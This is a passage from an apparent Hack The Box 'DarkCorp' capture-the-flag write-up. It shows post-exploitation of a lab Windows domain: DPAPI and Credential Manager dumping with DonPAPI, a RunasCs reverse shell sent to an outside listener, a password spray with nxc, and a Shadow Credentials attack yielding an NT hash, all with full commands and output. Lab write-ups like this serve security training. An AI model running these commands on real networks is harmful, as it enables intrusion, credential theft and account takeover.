Windows Defender Cleanup                          SYSTEM          Highest                                                                         C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.24090.11-0\MpCmdRun.exe -IdleTask -TaskName ...
Windows Defender Scheduled Scan                   SYSTEM          Highest DailyTrigger                                                            C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.24090.11-0\MpCmdRun.exe Scan -ScheduleJob -S...
Windows Defender Verification                     SYSTEM          Highest                                                                         C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.24090.11-0\MpCmdRun.exe -IdleTask -TaskName ...
QueueReporting                                    SYSTEM          Highest BootTrigger,Trigger,Trigger,Trigger,TimeTrigger                         %windir%\system32\wermgr.exe -upload
BfeOnServiceStartTypeChange                       SYSTEM          Limited EventTrigger                                                            %windir%\system32\rundll32.exe bfe.dll,BfeOnServiceStartTypeChange
Refresh Group Policy Cache                        SYSTEM          Limited Trigger
Scheduled Start                                   SYSTEM          Limited TimeTrigger,SessionStateChangeTrigger,SessionStateChangeTrigger,Trigger C:\Windows\system32\sc.exe start wuauserv
CacheTask                                                         Limited LogonTrigger
```

The two custom entries, `CleanupScript` and `HTB-Stability`, confirm the suspicion: the top row shows `cleanup.ps1` is run **as the local `Administrator` user** on a daily trigger, and `HTB-Stability.exe restore` runs as **SYSTEM** on an event trigger. Because `CleanupScript` is explicitly configured to run under the `Administrator` identity (not just `SYSTEM`), Windows must be storing that account's credentials somewhere accessible to the Task Scheduler service in order to launch the task non-interactively — which is exactly the kind of credential-at-rest that DPAPI (the Windows Data Protection API) and the Credential Manager vault are designed to protect, and exactly the kind of artifact worth hunting for next.

#### 16.5 Confirming Task Scheduling Details

To double check the claim that `CleanupScript` runs on a tight, recurring interval (useful to know if we need the task to actually fire for a technique to work), its trigger metadata is inspected directly:

```shell
*Evil-WinRM* PS C:\Users\Administrator> Get-ScheduledTask -TaskName "CleanupScript" | Format-List *


State                 : Ready
Actions               : {MSFT_TaskExecAction}
Author                : darkcorp\Administrator
Date                  : 2025-01-20T14:01:13.0140782
Description           : Cleanup every 2 mins
Documentation         :
Principal             : MSFT_TaskPrincipal2
SecurityDescriptor    :
Settings              : MSFT_TaskSettings3
Source                :
TaskName              : CleanupScript
TaskPath              : \
Triggers              : {MSFT_TaskDailyTrigger}
URI                   : \CleanupScript
Version               :
PSComputerName        :
CimClass              : Root/Microsoft/Windows/TaskScheduler:MSFT_ScheduledTask
CimInstanceProperties : {Actions, Author, Date, Description...}
CimSystemProperties   : Microsoft.Management.Infrastructure.CimSystemProperties
```

The task's own description states "Cleanup every 2 mins" — confirmed with a deeper look at its trigger repetition settings:

```shell
*Evil-WinRM* PS C:\Users\Administrator> Get-ScheduledTask -TaskName "CleanupScript" | ForEach-Object { $t=$_; $t.Triggers | ForEach-Object { [pscustomobject]@{ Task=$t.TaskName; TriggerType=($_.CimClass.CimClassName -replace 'MSFT_Task',''); Enabled=$_.Enabled; StartBoundary=$_.StartBoundary; EndBoundary=$_.EndBoundary; ExecutionTimeLimit=$_.ExecutionTimeLimit; DaysInterval=$_.DaysInterval; Repetition_Interval=$_.Repetition.Interval; Repetition_Duration=$_.Repetition.Duration; Repetition_StopAtEnd=$_.Repetition.StopAtDurationEnd; RandomDelay=$_.RandomDelay } } } | Format-List


Task                 : CleanupScript
TriggerType          : DailyTrigger
Enabled              : True
StartBoundary        : 2025-01-20T14:00:09
EndBoundary          :
ExecutionTimeLimit   : PT5M
DaysInterval         : 1
Repetition_Interval  : PT2M
Repetition_Duration  :
Repetition_StopAtEnd : False
RandomDelay          :
```

The `Repetition_Interval` value of `PT2M` (ISO 8601 duration notation for "2 minutes") confirms the task really does fire every two minutes — meaning any stored credential for `Administrator` used to launch it should be freshly and reliably accessible, rather than a one-off historical artifact.

#### 16.6 Checking Available Credential-Related PowerShell Modules

```shell
*Evil-WinRM* PS C:\Users\Administrator> Get-Module -ListAvailable


    Directory: C:\Program Files\WindowsPowerShell\Modules


ModuleType Version    Name                                ExportedCommands
---------- -------    ----                                ----------------
Binary     2.0        CredentialManager                   {Get-StoredCredential, New-StoredCredential, Remove-StoredCredential, Get-StrongPassword}
Script     1.0.1      Microsoft.PowerShell.Operation.V... {Get-OperationValidation, Invoke-OperationValidation}
Binary     1.0.0.1    PackageManagement                   {Find-Package, Get-Package, Get-PackageProvider, Get-PackageSource...}
Script     3.4.0      Pester                              {Describe, Context, It, Should...}
Script     1.0.0.1    PowerShellGet                       {Install-Module, Find-Module, Save-Module, Update-Module...}
Script     2.0.0      PSReadline                          {Get-PSReadLineKeyHandler, Set-PSReadLineKeyHandler, Remove-PSReadLineKeyHandler, Get-PSReadLineOption...}


    Directory: C:\Windows\system32\WindowsPowerShell\v1.0\Modules


ModuleType Version    Name                                ExportedCommands
---------- -------    ----                                ----------------
Manifest   2.0.0.0    AppLocker                           {Get-AppLockerFileInformation, Get-AppLockerPolicy, New-AppLockerPolicy, Set-AppLockerPolicy...}
Manifest   2.0.1.0    Appx                                {Add-AppxPackage, Get-AppxPackage, Get-AppxPackageManifest, Remove-AppxPackage...}
Manifest   1.0        BestPractices                       {Get-BpaModel, Get-BpaResult, Invoke-BpaModel, Set-BpaResult}
Manifest   2.0.0.0    BitsTransfer                        {Add-BitsFile, Complete-BitsTransfer, Get-BitsTransfer, Remove-BitsTransfer...}
Manifest   1.0.0.0    BranchCache                         {Add-BCDataCacheExtension, Clear-BCCache, Disable-BC, Disable-BCDowngrading...}
Manifest   1.0.0.0    CimCmdlets                          {Get-CimAssociatedInstance, Get-CimClass, Get-CimInstance, Get-CimSession...}
Manifest   1.0        ConfigCI                            {Get-SystemDriver, New-CIPolicyRule, New-CIPolicy, Get-CIPolicy...}
Manifest   1.0        ConfigDefender                      {Get-MpPreference, Set-MpPreference, Add-MpPreference, Remove-MpPreference...}
Manifest   1.0        ConfigDefenderPerformance           {New-MpPerformanceRecording, Get-MpPerformanceReport}
Manifest   1.0        Defender                            {Get-MpPreference, Set-MpPreference, Add-MpPreference, Remove-MpPreference...}
Manifest   1.0.3.0    DeliveryOptimization                {Get-DeliveryOptimizationLog, Get-DeliveryOptimizationLogAnalysis, Delete-DeliveryOptimizationCache, Disable-DeliveryOptimizationVerboseLogs...}
Manifest   1.0.0.0    DirectAccessClientComponents        {Disable-DAManualEntryPointSelection, Enable-DAManualEntryPointSelection, Get-DAClientExperienceConfiguration, Get-DAEntryPointTableItem...}
Script     3.0        Dism                                {Add-AppxProvisionedPackage, Add-WindowsDriver, Add-WindowsCapability, Add-WindowsImage...}
Manifest   1.0.0.0    DnsClient                           {Resolve-DnsName, Clear-DnsClientCache, Get-DnsClient, Get-DnsClientCache...}
Manifest   1.0.0.0    EventTracingManagement              {Start-EtwTraceSession, New-EtwTraceSession, Get-EtwTraceSession, Update-EtwTraceSession...}
Script     2020.6.... Get-NetView                         Get-NetView
Script     1.1.0.0    IISAdministration                   {Get-IISAppPool, Start-IISCommitDelay, Stop-IISCommitDelay, Get-IISSite...}
Manifest   2.0.0.0    International                       {Get-WinDefaultInputMethodOverride, Set-WinDefaultInputMethodOverride, Get-WinHomeLocation, Set-WinHomeLocation...}
Manifest   1.0.0.0    iSCSI                               {Get-IscsiTargetPortal, New-IscsiTargetPortal, Remove-IscsiTargetPortal, Update-IscsiTargetPortal...}
Manifest   2.0.0.0    IscsiTarget                         {Add-ClusteriSCSITargetServerRole, Add-IscsiVirtualDiskTargetMapping, Checkpoint-IscsiVirtualDisk, Convert-IscsiVirtualDisk...}
Manifest   1.0.0.0    Kds                                 {Add-KdsRootKey, Get-KdsRootKey, Test-KdsRootKey, Set-KdsConfiguration...}
Script     1.0.0.0    LAPS                                {Find-LapsADExtendedRights, Get-LapsADPassword, Invoke-LapsPolicyProcessing, Reset-LapsPassword...}
Manifest   1.0.1.0    Microsoft.PowerShell.Archive        {Compress-Archive, Expand-Archive}
Manifest   3.0.0.0    Microsoft.PowerShell.Diagnostics    {Get-WinEvent, Get-Counter, Import-Counter, Export-Counter...}
Manifest   3.0.0.0    Microsoft.PowerShell.Host           {Start-Transcript, Stop-Transcript}
Manifest   1.0.0.0    Microsoft.PowerShell.LocalAccounts  {Add-LocalGroupMember, Disable-LocalUser, Enable-LocalUser, Get-LocalGroup...}
Manifest   3.1.0.0    Microsoft.PowerShell.Management     {Add-Content, Clear-Content, Clear-ItemProperty, Join-Path...}
Script     1.0        Microsoft.PowerShell.ODataUtils     Export-ODataEndpointProxy
Manifest   3.0.0.0    Microsoft.PowerShell.Security       {Get-Acl, Set-Acl, Get-PfxCertificate, Get-Credential...}
Manifest   3.1.0.0    Microsoft.PowerShell.Utility        {Format-List, Format-Custom, Format-Table, Format-Wide...}
Script     2.0.0.0    Microsoft.ServerCore.SConfig        {Invoke-SConfig, Invoke-SConfigLogon, Get-SConfig, Set-SConfig...}
Manifest   3.0.0.0    Microsoft.WSMan.Management          {Disable-WSManCredSSP, Enable-WSManCredSSP, Get-WSManCredSSP, Set-WSManQuickConfig...}
Manifest   1.0        MMAgent                             {Disable-MMAgent, Enable-MMAgent, Set-MMAgent, Get-MMAgent...}
Manifest   1.0.0.0    MsDtc                               {New-DtcDiagnosticTransaction, Complete-DtcDiagnosticTransaction, Join-DtcDiagnosticResourceManager, Receive-DtcDiagnosticTransaction...}
Manifest   2.0.0.0    NetAdapter                          {Disable-NetAdapter, Disable-NetAdapterBinding, Disable-NetAdapterChecksumOffload, Disable-NetAdapterEncapsulatedPacketTaskOffload...}
Manifest   1.0.0.0    NetConnection                       {Get-NetConnectionProfile, Set-NetConnectionProfile}
Manifest   1.0.0.0    NetEventPacketCapture               {New-NetEventSession, Remove-NetEventSession, Get-NetEventSession, Set-NetEventSession...}
Manifest   2.0.0.0    NetLbfo                             {Add-NetLbfoTeamMember, Add-NetLbfoTeamNic, Get-NetLbfoTeam, Get-NetLbfoTeamMember...}
Manifest   1.0.0.0    NetNat                              {Get-NetNat, Get-NetNatExternalAddress, Get-NetNatStaticMapping, Get-NetNatSession...}
Manifest   2.0.0.0    NetQos                              {Get-NetQosPolicy, Set-NetQosPolicy, Remove-NetQosPolicy, New-NetQosPolicy}
Manifest   2.0.0.0    NetSecurity                         {Get-DAPolicyChange, New-NetIPsecAuthProposal, New-NetIPsecMainModeCryptoProposal, New-NetIPsecQuickModeCryptoProposal...}
Manifest   1.0.0.0    NetSwitchTeam                       {New-NetSwitchTeam, Remove-NetSwitchTeam, Get-NetSwitchTeam, Rename-NetSwitchTeam...}
Manifest   1.0.0.0    NetTCPIP                            {Get-NetIPAddress, Get-NetIPInterface, Get-NetIPv4Protocol, Get-NetIPv6Protocol...}
Manifest   1.0.0.0    NetworkConnectivityStatus           {Get-DAConnectionStatus, Get-NCSIPolicyConfiguration, Reset-NCSIPolicyConfiguration, Set-NCSIPolicyConfiguration}
Manifest   1.0.0.0    NetworkTransition                   {Add-NetIPHttpsCertBinding, Disable-NetDnsTransitionConfiguration, Disable-NetIPHttpsProfile, Disable-NetNatTransitionConfiguration...}
Manifest   1.0        NFS                                 {Get-NfsMappedIdentity, Get-NfsNetgroup, Install-NfsMappingStore, New-NfsMappedIdentity...}
Manifest   1.0.0.0    PcsvDevice                          {Get-PcsvDevice, Start-PcsvDevice, Stop-PcsvDevice, Restart-PcsvDevice...}
Binary     1.0.0.0    PersistentMemory                    {Get-PmemDisk, Get-PmemPhysicalDevice, Get-PmemUnusedRegion, New-PmemDisk...}
Manifest   1.0.0.0    PKI                                 {Add-CertificateEnrollmentPolicyServer, Export-Certificate, Export-PfxCertificate, Get-CertificateAutoEnrollmentPolicy...}
Manifest   1.0.0.0    PlatformIdentifier                  Get-PlatformIdentifier
Manifest   1.0.0.0    PnpDevice                           {Get-PnpDevice, Get-PnpDeviceProperty, Enable-PnpDevice, Disable-PnpDevice}
Manifest   1.1        PrintManagement                     {Add-Printer, Add-PrinterDriver, Add-PrinterPort, Get-PrintConfiguration...}
Binary     1.0.12     ProcessMitigations                  {Get-ProcessMitigation, Set-ProcessMitigation, ConvertTo-ProcessMitigationPolicy}
Manifest   1.1        PSDesiredStateConfiguration         {Set-DscLocalConfigurationManager, Start-DscConfiguration, Test-DscConfiguration, Publish-DscConfiguration...}
Script     1.0.0.0    PSDiagnostics                       {Disable-PSTrace, Disable-PSWSManCombinedTrace, Disable-WSManTrace, Enable-PSTrace...}
Binary     1.1.0.0    PSScheduledJob                      {New-JobTrigger, Add-JobTrigger, Remove-JobTrigger, Get-JobTrigger...}
Manifest   2.0.0.0    PSWorkflow                          {New-PSWorkflowExecutionOption, New-PSWorkflowSession, nwsn}
Manifest   1.0.0.0    PSWorkflowUtility                   Invoke-AsWorkflow
Manifest   2.0.0.0    RemoteDesktop                       {Get-RDCertificate, Set-RDCertificate, New-RDCertificate, New-RDVirtualDesktopDeployment...}
Manifest   1.0.0.0    ScheduledTasks                      {Get-ScheduledTask, Set-ScheduledTask, Register-ScheduledTask, Unregister-ScheduledTask...}
Manifest   2.0.0.0    SecureBoot                          {Confirm-SecureBootUEFI, Set-SecureBootUEFI, Get-SecureBootUEFI, Format-SecureBootUEFI...}
Manifest   1.0.0.0    SecurityCmdlets                     {Backup-SecurityPolicy, Restore-SecurityPolicy, Backup-AuditPolicy, Restore-AuditPolicy}
Script     1.0.0.0    ServerCore                          {Get-DisplayResolution, Set-DisplayResolution}
Script     2.0.0.0    ServerManager                       {Get-WindowsFeature, Install-WindowsFeature, Uninstall-WindowsFeature, Enable-ServerManagerStandardUserRemoting...}
Cim        1.0.0.0    ServerManagerTasks                  {Get-SMCounterSample, Get-SMPerformanceCollector, Start-SMPerformanceCollector, Stop-SMPerformanceCollector...}
Manifest   2.0.0.0    SmbShare                            {Get-SmbShare, Remove-SmbShare, Set-SmbShare, Block-SmbShareAccess...}
Manifest   2.0.0.0    SmbWitness                          {Get-SmbWitnessClient, Move-SmbWitnessClient, gsmbw, msmbw...}
Manifest   2.0.0.0    SoftwareInventoryLogging            {Get-SilComputer, Get-SilComputerIdentity, Get-SilSoftware, Get-SilWindowsUpdate...}
Manifest   2.0.0.0    Storage                             {Add-InitiatorIdToMaskingSet, Add-PartitionAccessPath, Add-PhysicalDisk, Add-StorageFaultDomain...}
Manifest   1.0.0.0    StorageBusCache                     {Clear-StorageBusDisk, Disable-StorageBusCache, Disable-StorageBusDisk, Enable-StorageBusCache...}
Manifest   2.0.0.0    TLS                                 {New-TlsSessionTicketKey, Enable-TlsSessionTicketKey, Disable-TlsSessionTicketKey, Export-TlsSessionTicketKey...}
Manifest   2.0.0.0    TrustedPlatformModule               {Get-Tpm, Initialize-Tpm, Clear-Tpm, Unblock-Tpm...}
Manifest   1.0.0.0    UserAccessLogging                   {Enable-Ual, Disable-Ual, Get-Ual, Get-UalDns...}
Script     1.0.0.0    VMDirectStorage                     {Get-VMDirectVirtualDisk, Add-VMDirectVirtualDisk, Remove-VMDirectVirtualDisk, Initialize-Volume...}
Manifest   2.0.0.0    VpnClient                           {Add-VpnConnection, Set-VpnConnection, Remove-VpnConnection, Get-VpnConnection...}
Manifest   1.0.0.0    Wdac                                {Get-OdbcDriver, Set-OdbcDriver, Get-OdbcDsn, Add-OdbcDsn...}
Manifest   1.0.0.0    WebAdministration                   {Start-WebCommitDelay, Stop-WebCommitDelay, Get-WebConfigurationLock, Remove-WebConfigurationLock...}
Manifest   2.0.0.0    Whea                                {Get-WheaMemoryPolicy, Set-WheaMemoryPolicy}
Script     1.0        WindowsErrorReporting               {Enable-WindowsErrorReporting, Disable-WindowsErrorReporting, Get-WindowsErrorReporting}
Manifest   1.0.0.0    WindowsUpdate                       Get-WindowsUpdateLog
Script     1.0.0.0    WinHttpProxy                        {Get-WinhttpProxy, Export-WinhttpProxy, Reset-WinhttpProxy, Import-WinhttpProxy...}
```

The first entry listed, `CredentialManager`, is notable on its own: it is a third-party module (not shipped by default with Windows) that provides `Get-StoredCredential`/`New-StoredCredential` cmdlets for reading and writing entries in the Windows Credential Manager vault via DPAPI. Its presence here, on a box that already has an Administrator-run scheduled task, is a strong signal that it was deliberately installed to support exactly the kind of credential storage/retrieval this task relies on.

Because the scheduled task runs as the *local* Administrator account rather than a domain account, there is limited value in simply being able to "run scheduled tasks as this user" in the abstract — we are already that user. What matters is whatever secret the Credential Manager vault happens to be protecting, since it could easily be a different, more broadly useful password (e.g., reused elsewhere, or belonging to a domain identity).

#### 16.7 DPAPI Master Keys and Credential History

`Get-StoredCredential` is tried directly first, but fails in this particular WinRM session context — DPAPI-protected secrets are tied to the user profile and logon session that originally encrypted them, and a remote WinRM session does not always load the same user profile context needed to unlock the vault transparently:

```powershell
*Evil-WinRM* PS C:\Users\Administrator> Get-StoredCredential
CredEnumerate failed with the error code 1312.
```

No cached credentials are found directly in the Administrator's home directory via this cmdlet, but the underlying DPAPI key material is still present on disk:

```powershell
*Evil-WinRM* PS C:\Users\Administrator\AppData\Roaming\Microsoft> ls -force Protect


    Directory: C:\Users\Administrator\AppData\Roaming\Microsoft\Protect


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d---s-         1/15/2025   4:11 PM                S-1-5-21-2988385993-1727309239-2541228647-500
-a-hs-         1/15/2025   4:11 PM            168 CREDHIST
-a-hs-         1/15/2025   4:11 PM             76 SYNCHIST
```

`CREDHIST` is a DPAPI artifact that stores a user's historical password hashes, used to derive older master keys if needed. The SID-named subdirectory holds the actual DPAPI **master keys** themselves, used to decrypt protected blobs such as stored credentials:

```powershell
*Evil-WinRM* PS C:\Users\Administrator\AppData\Roaming\Microsoft\Protect\S-1-5-21-2988385993-1727309239-2541228647-500> ls -force


    Directory: C:\Users\Administrator\AppData\Roaming\Microsoft\Protect\S-1-5-21-2988385993-1727309239-2541228647-500


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a-hs-         1/15/2025   4:11 PM            468 189c6409-5515-4114-81d2-6dde4d6912ce
-a-hs-         1/16/2025  10:35 AM            468 6037d071-cac5-481e-9e08-c4296c0a7ff7
-a-hs-        12/18/2026   6:55 PM            468 c740db89-8618-4c2e-939c-e22c0e501696
-a-hs-        12/18/2026   6:55 PM             24 Preferred
```

Rather than manually decrypting each master key and credential blob by hand, a dedicated tool is used that automates the whole DPAPI extraction chain end-to-end.

#### 16.8 Automated DPAPI/Credential Extraction with DonPAPI

[DonPAPI](https://github.com/login-securite/DonPAPI) automates remote DPAPI secret extraction: it connects to a target over SMB/RPC using already-available credentials (here, the Kerberos ticket already cached via `-k`), pulls down the SAM, LSA secrets, DPAPI master keys, Credential Manager vault entries, browser-saved passwords, and more, then decrypts everything it can using the recovered keys.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ DonPAPI collect -k --no-pass -t WEB-01.darkcorp.htb
[💀] [+] First time use detected. Creating home directory
[💀] [+] DonPAPI Version 2.0.1
[💀] [+] Output directory at /home/kuroshiro/.donpapi
[💀] [+] Loaded 1 targets
[💀] [+] Recover file available at /home/kuroshiro/.donpapi/recover/recover_1797669692
[WEB-01.darkcorp.htb] [+] Starting gathering credz
[WEB-01.darkcorp.htb] [+] Dumping SAM
[WEB-01.darkcorp.htb] [$] [SAM] Got 4 accounts
[WEB-01.darkcorp.htb] [+] Dumping LSA
[WEB-01.darkcorp.htb] [+] Dumping User and Machine masterkeys
[WEB-01.darkcorp.htb] [$] [DPAPI] Got 6 masterkeys
[WEB-01.darkcorp.htb] [+] Dumping User Chromium Browsers
[WEB-01.darkcorp.htb] [+] Dumping User and Machine Certificates
[WEB-01.darkcorp.htb] [+] Dumping User and Machine Credential Manager
[WEB-01.darkcorp.htb] [$] [CredMan] [SYSTEM] Domain:batch=TaskScheduler:Task:{7D87899F-85ED-49EC-B9C3-8249D246D1D6} - WEB-01\Administrator:But_Lying_Aid9!
[WEB-01.darkcorp.htb] [+] Gathering recent files and desktop files
[WEB-01.darkcorp.htb] [+] Dumping User Firefox Browser
[WEB-01.darkcorp.htb] [+] Dumping MobaXterm credentials
[WEB-01.darkcorp.htb] [+] Dumping MRemoteNg Passwords
[WEB-01.darkcorp.htb] [+] Dumping User's RDCManager
[WEB-01.darkcorp.htb] [+] Dumping SCCM Credentials
[WEB-01.darkcorp.htb] [+] Dumping User and Machine Vaults
[WEB-01.darkcorp.htb] [+] Dumping VNC Credentials
[WEB-01.darkcorp.htb] [+] Dumping Wifi profiles
DonPAPI running against 1 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

The `Credential Manager` section of the output is exactly what was hoped for: it decrypts the vault entry tied to the `TaskScheduler` task we already identified, revealing the plaintext password Windows is storing on `Administrator`'s behalf to launch `CleanupScript`: **`But_Lying_Aid9!`**

#### 16.9 Confirming the Credential and Pivoting to a Full-Context Shell

To make full, interactive use of this password (rather than only via WinRM's existing session), [RunasCs.exe](https://github.com/antonioCoco/RunasCs) is used to spawn a new process as `administrator` with this password, redirected back to a reverse shell listener — this gives a session with the full, "normal" logon context that a locally-launched process would have, rather than the sometimes-restricted context of a remote WinRM token.

```powershell
*Evil-WinRM* PS C:\ProgramData> .\RunasCs.exe administrator 'But_Lying_Aid9!' cmd.exe -r 10.10.15.151:443

[+] Running in session 0 with process function CreateProcessWithTokenW()
[+] Using Station\Desktop: Service-0x0-30d1a3$\Default
[+] Async process 'C:\Windows\system32\cmd.exe' with pid 2588 created in background.
```

The listener confirms the connection:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ sudo rlwrap -cAr nc -lnvp 443   
[sudo] password for kuroshiro: 
listening on [any] 443 ...
connect to [10.10.15.151] from (UNKNOWN) [10.129.232.7] 53355
Microsoft Windows [Version 10.0.20348.2113]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>
```

Switching to PowerShell inside this new, full-context shell:

```powershell
C:\Windows\system32>powershell
powershell
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

Install the latest PowerShell for new features and improvements! https://aka.ms/PSWindows

PS C:\Windows\system32>
```

#### 16.10 Discovering a Second, Older Administrator Password via the Vault

With a proper interactive logon context now established, `Get-StoredCredential` from the `CredentialManager` module is retried — and this time it succeeds, because the DPAPI vault is now accessible under this freshly-created logon session:

```powershell
PS C:\Windows\system32> $c=Get-StoredCredential; "User: $($c.GetNetworkCredential().Username)`nPass: $($c.GetNetworkCredential().Password)"
$c=Get-StoredCredential; "User: $($c.GetNetworkCredential().Username)`nPass: $($c.GetNetworkCredential().Password)"
User: Administrator
Pass: Pack_Beneath_Solid9!
```

This password, `Pack_Beneath_Solid9!`, is clearly a *different* value from the one just used to launch this very session (`But_Lying_Aid9!`), which means it must be an older, previously-rotated Administrator password still lingering in the vault's history. A stale local-admin password on its own is not especially useful — but local administrator passwords (especially on boxes that were cloned, imaged, or set up from the same template) are frequently reused across multiple accounts in an environment, including domain accounts. This makes it an excellent candidate for a **password spray** against the domain.

#### 16.11 Building a Domain User List

`nxc`'s `--users` module is used against the Domain Controller (still authenticated as `victor.r`) to enumerate every domain account, and the output is cleaned up with `awk`/`grep` into a flat username list:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ nxc smb 172.16.20.1 -u victor.r -p victor1gustavo@# --users | awk '{print $5}' | grep -v '[\[-]' > users.txt

┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ cat users.txt                                                                   
Administrator
Guest
krbtgt
victor.r
svc_acc
john.w
angela.w
angela.w.adm
taylor.b
taylor.b.adm
eugene.b
bryce.c
```

Interestingly, several accounts follow a naming convention that pairs a regular user (`john.w`, `angela.w`, `taylor.b`) with a corresponding, presumably more-privileged `.adm` administrative counterpart (`angela.w.adm`, `taylor.b.adm`) — a common Tiered Administration pattern worth remembering for later.

#### 16.12 Password Spraying the Recovered Credential

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ nxc smb 172.16.20.1 -u users.txt -p 'Pack_Beneath_Solid9!' --continue-on-success
SMB         172.16.20.1     445    DC-01            [*] Windows Server 2022 Build 20348 x64 (name:DC-01) (domain:darkcorp.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         172.16.20.1     445    DC-01            [-] darkcorp.htb\Administrator:Pack_Beneath_Solid9! STATUS_LOGON_FAILURE 
SMB         172.16.20.1     445    DC-01            [-] darkcorp.htb\Guest:Pack_Beneath_Solid9! STATUS_LOGON_FAILURE 
SMB         172.16.20.1     445    DC-01            [-] darkcorp.htb\krbtgt:Pack_Beneath_Solid9! STATUS_LOGON_FAILURE 
SMB         172.16.20.1     445    DC-01            [-] darkcorp.htb\victor.r:Pack_Beneath_Solid9! STATUS_LOGON_FAILURE 
SMB         172.16.20.1     445    DC-01            [-] darkcorp.htb\svc_acc:Pack_Beneath_Solid9! STATUS_LOGON_FAILURE 
SMB         172.16.20.1     445    DC-01            [+] darkcorp.htb\john.w:Pack_Beneath_Solid9! 
SMB         172.16.20.1     445    DC-01            [-] darkcorp.htb\angela.w:Pack_Beneath_Solid9! STATUS_LOGON_FAILURE 
SMB         172.16.20.1     445    DC-01            [-] darkcorp.htb\angela.w.adm:Pack_Beneath_Solid9! STATUS_LOGON_FAILURE 
SMB         172.16.20.1     445    DC-01            [-] darkcorp.htb\taylor.b:Pack_Beneath_Solid9! STATUS_LOGON_FAILURE 
SMB         172.16.20.1     445    DC-01            [-] darkcorp.htb\taylor.b.adm:Pack_Beneath_Solid9! STATUS_LOGON_FAILURE 
SMB         172.16.20.1     445    DC-01            [-] darkcorp.htb\eugene.b:Pack_Beneath_Solid9! STATUS_LOGON_FAILURE 
SMB         172.16.20.1     445    DC-01            [-] darkcorp.htb\bryce.c:Pack_Beneath_Solid9! STATUS_LOGON_FAILURE 
```

Out of twelve accounts, exactly one matches: `john.w`. This single reused password is the next foothold into the broader domain user population, and it is the direct result of a password that was rotated locally on `WEB-01` but never fully purged from everywhere it was reused.

### 17. Escalating from `john.w` to `angela.w` via GenericWrite and Shadow Credentials

#### 17.1 Re-checking BloodHound with the New Credential

With `john.w`'s password confirmed valid, BloodHound's graph is revisited specifically from this principal's perspective, since outbound-edge ACL abuse opportunities often only become visible once the correct "from" node is selected.

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252Fzym1Wec1r0wTybUaeRsi%252FPasted%2520image%252020261219040348.png%3Falt%3Dmedia%26token%3Dc50b2021-2e33-4235-a967-de5b355fd6c9&width=768&dpr=3&quality=100&sign=b36fe203ac11ae699cb2df6ffd26df11&sv=3)

The graph reveals that `john.w` holds a **GenericWrite** privilege over the `angela.w` user object. `GenericWrite` is one of the most powerful ACL primitives an attacker can hold over another AD object: it allows modifying almost any non-protected attribute of that object, including security-relevant ones — which, since Windows Server 2016 added support for Key Trust / Windows Hello for Business authentication, famously includes the ability to write to an object's `msDS-KeyCredentialLink` attribute. This is the basis of the **Shadow Credentials** attack.

#### 17.2 Abusing GenericWrite with Certipy's Shadow Credentials Attack

`certipy-ad shadow auto` automates the entire Shadow Credentials chain: it generates a new certificate and corresponding Key Credential, writes that Key Credential onto the target object (using the attacker's existing `GenericWrite` rights), authenticates as the target via PKINIT using the new certificate, retrieves the resulting NT hash via the U2U trick, and then — importantly — restores the target object back to its original state to avoid leaving a persistent, detectable backdoor credential behind.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ certipy-ad shadow auto -username john.w -p Pack_Beneath_Solid9! -account angela.w -target dc-01.darkcorp.htb
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: The DNS query name does not exist: dc-01.darkcorp.htb.
[!] Use -debug to print a stacktrace
[*] Targeting user 'angela.w'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID 'f01e178efd76481995ab481de601ee47'
[*] Adding Key Credential with device ID 'f01e178efd76481995ab481de601ee47' to the Key Credentials for 'angela.w'
[*] Successfully added Key Credential with device ID 'f01e178efd76481995ab481de601ee47' to the Key Credentials for 'angela.w'
[*] Authenticating as 'angela.w' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'angela.w@darkcorp.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'angela.w.ccache'
[*] Wrote credential cache to 'angela.w.ccache'
[*] Trying to retrieve NT hash for 'angela.w'
[*] Restoring the old Key Credentials for 'angela.w'
[*] Successfully restored the old Key Credentials for 'angela.w'
[*] NT hash for 'angela.w': 957246c8137069bca672dc6aa0af7c7a
```

The DNS resolution warning is cosmetic (resolved locally via `/etc/hosts` instead) and does not stop the attack from completing: a certificate-backed Kerberos ticket for `angela.w` is obtained, and from it, the account's NTLM hash is recovered. The attack is self-cleaning, restoring `angela.w`'s original Key Credentials afterward.

#### 17.3 Validating the New Hash

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ nxc smb 172.16.20.1 -u angela.w -H 957246c8137069bca672dc6aa0af7c7a 
SMB         172.16.20.1     445    DC-01            [*] Windows Server 2022 Build 20348 x64 (name:DC-01) (domain:darkcorp.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         172.16.20.1     445    DC-01            [+] darkcorp.htb\angela.w:957246c8137069bca672dc6aa0af7c7a
```

The hash authenticates successfully, confirming full account takeover of `angela.w` without ever needing her real password.

### 18. Exploiting a UPN/Kerberos Principal Mismatch to Become `angela.w.adm`

#### 18.1 A Dead End in BloodHound, and a Promising Sibling Account

